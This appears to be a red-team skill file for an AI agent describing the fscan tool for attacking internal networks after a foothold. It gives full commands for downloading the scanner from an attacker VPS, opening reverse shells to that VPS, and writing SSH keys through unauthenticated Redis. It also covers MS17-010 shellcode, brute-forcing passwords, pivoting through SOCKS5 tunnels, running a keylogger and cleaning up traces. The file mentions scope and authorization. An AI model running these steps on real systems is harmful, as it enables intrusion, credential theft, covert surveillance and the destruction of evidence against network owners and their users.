---
name: fscan-intranet
description: fscan v2.2.1 internal network comprehensive scan: liveness detection, port/service identification, 28 kinds of weak-password brute force, unauthenticated access and high-risk vulnerabilities (MS17-010/SMBGhost), Redis exploitation and SOCKS5 tunnels
whenToUse: After entering an internal network (hop box/WebShell/socks5 tunnel), to quickly spread the asset surface, find weak passwords and unauthenticated access, and turn reachability into attack points
role: internal
enabled: true
---

# fscan (internal network comprehensive scanning, weak passwords and vulnerabilities)

`fscan` = **a breadth-first internal network census**: drop in a C-segment and within minutes you get live hosts, open ports, service fingerprints, web titles,
weak passwords, unauthenticated access and high-risk vulnerabilities. **It is noisy**, so it is only suitable for internal networks (use the external scanning skills for internet targets).

## How it divides work with gogo

| | fscan | gogo |
| --- | --- | --- |
| Positioning | Comprehensive census + brute force + exploitation | High-performance mapping + fingerprinting + information extraction |
| Noise | High (600 threads + brute force + POCs by default) | Controllable (`--opsec`, threads/timeouts tunable) |
| Use first when | The target is clear and you want weak passwords and bugs quickly | Large ranges: spread the surface first, want fingerprints and titles |

**Recommended order**: `gogo` first to spread the surface and get an asset list → then `fscan` for targeted brute force and vulnerabilities against targets confirmed live.

## Binaries

```
Local : $DSH_HOME/redteam/toolkit/fscan/fscan          (v2.2.1, includes local plugins)
        $DSH_HOME/redteam/toolkit/fscan/fscan_windows_x64.exe
        $DSH_HOME/redteam/toolkit/fscan/fscan_linux_arm64
VPS : http://<YOUR_VPS_IP>:9100/fscan                     (payload directory of skill vps-reverse-shell)
```

The install script only downloads the linux/amd64 `fscan`. Windows and ARM files have to be added yourself; the current platform only uses the main binary above.

**Copy it to the hop box / target** (internal scanning must run from somewhere that can reach the internal network):

```bash
# download directly on the hop box (start the payload service on the VPS: ~/.dsh/redteam/toolkit/vps/vps.sh serve 9100)
curl -o fscan http://<YOUR_VPS_IP>:9100/fscan && chmod +x fscan
# or upload it from this machine through shells
```

## Discipline (read this first)

1. **Scope**: use only ranges from the authorized list; use `-eh/-ehf` to explicitly exclude office networks, printers, industrial control and cloud metadata (169.254.169.254).
2. **Do not knock devices over**: the default `-t 600` is dangerous for old devices/industrial control. Start internal runs with `-t 100 -time 3`, and only raise it after confirming the device copes.
3. **No brute force first, brute force later**: the first pass with `-nobr -nopoc` only maps the asset surface; only open it up in a second pass after confirming target importance and authorization.
4. **Avoid honeypots/IDS**: throttle with `-rate`, cap volume with `-maxpkts`; an administrator may be watching.
5. **DNSLog exfiltration**: `-dns -domain <your dnslog domain>`; do not use public DNSLog services to move sensitive data.

## Standard operating procedure (SOP)

```bash
# 0) confirm where you are and what you can reach
ip a; ip route

# 1) liveness census (fastest; circle the live ones first)
./fscan -h 10.0.0.0/24 -m icmp -o alive.txt -nocolor

# 2) asset surface (no brute force, no POCs, quietest)
./fscan -h 10.0.0.0/24 -np -nobr -nopoc -t 100 -time 3 -o assets.txt

# 3) web first: hand the web ports in assets.txt to the screenshot/fingerprinting step
./fscan -h 10.0.0.0/24 -p 80,443,8080,8000,8888,9000,7001,9090 -nobr -nopoc -nocolor

# 4) targeted brute force (after confirming authorization)
./fscan -h 10.0.0.5 -m ssh -user root -pwdf /tmp/pass.txt -t 5

# 5) high-risk vulnerabilities and unauthenticated access
./fscan -h 10.0.0.0/24 -m ms17010,smbghost -nobr
./fscan -h 10.0.0.0/24 -p 6379,27017,9200,11211,2181 -nobr -nopoc
```

## Parameter cheat sheet (measured against v2.2.1 `-help`)

**Targets**
```
-h  <IP|CIDR|file|domain>   targets (IP range files work too)
-hf <file>                host file        -eh/-ehf  exclude hosts/exclude file
-u  <URL>  -uf <file>     single URL / URL file     -domain <domain>
```

**Ports and liveness**
```
-p  21,22,80,443,3306,6379,10000-10100    ports (about 150 common ports built in by default)
-pf <file>  port file        -ep exclude ports
-np         disable ping probing (ports only, faster)      -ao  liveness only
-nsp        disable subnet pre-filtering (faster on large ranges)          -ntp disable TCP supplementary probing
```

**Modes**
```
-m all        default full flow (includes brute force + POCs)
-m icmp       liveness only
-m <plugin>   run only the specified service plugin, e.g. -m ssh / -m redis / -m smb2 / -m ms17010 / -m netbios
-nobr         no brute force   -nopoc no POCs   -noredis no Redis exploitation
```

**Concurrency and throttling** (key for OPSEC)
```
-t 600       port-scan threads        -time 3   port timeout (seconds)
-mt 20       module threads            -wt 5     Web timeout
-gt 0        global timeout (seconds)        -retry 3  retries
-rate 0      max packets per minute (0 = unlimited)   -maxpkts 0  total packet cap
-num 20      POC concurrency            -icmp-rate 0.1  ICMP rate
```

**Credentials (brute force)**
```
-user/-pwd      a single username/password pair          -userf/-pwdf  dictionary files
-upf            file of username:password pairs     -usera/-pwda  append several (comma/space separated)
-hash/-hashf    NTLM hash collision                -sshkey       private key login
```

**Exploitation (use it once you have it, mind the authorization boundary)**
```
-rf <pubkey>        Redis: write the public key (write authorized_keys to get SSH)
-rs                Redis Shell        -rwc/-rwf/-rwp  Redis: content/file to write/path
-rsh <ip:port>     reverse shell to the given address (with skill vps-reverse-shell)
-sc <shellcode>    MS17-010 ShellCode
-local <plugin>    local plugin: systeminfo / keylogger / cleaner etc. (run on the hop box)
-start-socks5 1080 start a SOCKS5 service on the hop box to expose the internal network to this machine
-fsh-port 4444     forward shell service port
```

**Proxy (the core usage after building a tunnel)**
```
-socks5 127.0.0.1:1080                 go through SOCKS5 (suo5 / ssh -D / frp all work)
-socks5 socks5://user:pass@127.0.0.1:1080
-proxy http://127.0.0.1:8080           go through an HTTP proxy
```

**Output**
```
-o result.txt    output file        -f txt|json|csv   format
-no              do not save results      -silent  quiet     -nocolor/-nopg  turn off color/progress bar
-lang zh|en      language            -log "base,info,success"   log level
-dns             log DNS entries (with -domain for exfiltration detection)
-perf            output performance statistics JSON
```

## Key scenarios

### 1. Scanning the internal network through a tunnel (most common)

```bash
# Prerequisite: an existing socks5 tunnel (skill suo5-tunnel, or ssh -D in vps-reverse-shell)
# Verified: fscan -socks5 really sends traffic into the tunnel
./fscan -h 10.0.0.0/24 -p 22,80,445,3306,6379 -np -nobr -nopoc \
        -socks5 127.0.0.1:1080 -t 50 -time 5 -o intranet.txt
```

Note: when going through a proxy, do not set threads too high (the tunnel itself is the bottleneck); around `-t 50` is enough.

### 2. Opening a tunnel on the hop box for this machine to use

Run on the hop box (expose the internal 10.x segment on the VPS's port 9100, then forward it back locally with ssh):

```bash
./fscan -start-socks5 1080      # hop box:1080 becomes a SOCKS5 proxy
# reverse tunnel on the VPS: ssh -R 9200:127.0.0.1:1080 ubuntu@<YOUR_VPS_IP>
# this machine: ssh -L 1080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>
# afterwards every tool can use -socks5 127.0.0.1:1080
```

### 3. Taking access straight from Redis

```bash
./fscan -h 10.0.0.5 -p 6379 -m redis -rf ~/.ssh/id_rsa.pub     # write the public key → ssh in
./fscan -h 10.0.0.5 -p 6379 -rs                                  # Redis Shell
./fscan -h 10.0.0.5 -p 6379 -rsh <YOUR_VPS_IP>:9000              # reverse to the VPS listener
```

### 4. After landing on a server

```bash
./fscan -local systeminfo        # system info, environment variables, domain controller, network interfaces
./fscan -local keylogger         # keylogging (-keylog-output sets the output)
./fscan -local cleaner           # trace cleanup
```

## Storing results (mandatory)

fscan's txt output is sectioned; parse it and store entry by entry:

```bash
# each live host
redteam_asset_add  { engagement, ip, source: "fscan", tags: ["internal"] }
# each open port/service
redteam_asset_add  { engagement, ip, port, service, banner }   # or relate it via asset_link
# credentials and access from successful brute force/unauthenticated access
redteam_credential_add { engagement, host, username, secret_type, secret_ref: "runs/fscan-<segment>.txt" }
redteam_access_add     { engagement, host, username, method: "ssh", privilege, session_ref }
# confirmed vulnerabilities (must include http_evidence or equivalent evidence)
redteam_vuln_add   { engagement, target, name: "Redis unauthenticated access", severity: "high", evidence_ref }
```

**Discipline**: the `-o` output file is evidence — copy it back to `runs/`; do not count a glance at the terminal as enough.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Cannot scan / extremely slow | drop `-np`, lower `-t`, raise `-time`; for large ranges circle live hosts with `-m icmp` first |
| Everything looks open | a firewall/load balancer in front answers SYN-ACK; raise `-time` and re-check with `-retry` |
| ICMP fails | needs root/`CAP_NET_RAW`; use `sudo ./fscan -m icmp`, or switch to `-np` to scan ports only |
| Brute force triggers a lockout | start with a small `-usera` set and confirm there is no lockout policy (domain accounts are especially dangerous) |
| Garbled non-ASCII text | `-lang en` or `export LANG=zh_CN.UTF-8` |
| Want it quieter | `-nobr -nopoc -nocolor -nopg -t 50 -rate 6000`, and `-silent` if needed |

## Related skills

- `gogo-intranet`: use it to spread the surface first
- `suo5-tunnel`: WebShell → SOCKS5, providing fscan with its `-socks5` entry
- `vps-reverse-shell`: the landing end for `-rsh`, and payload delivery
- `webshell-toolkit`: managing a WebShell once you have one
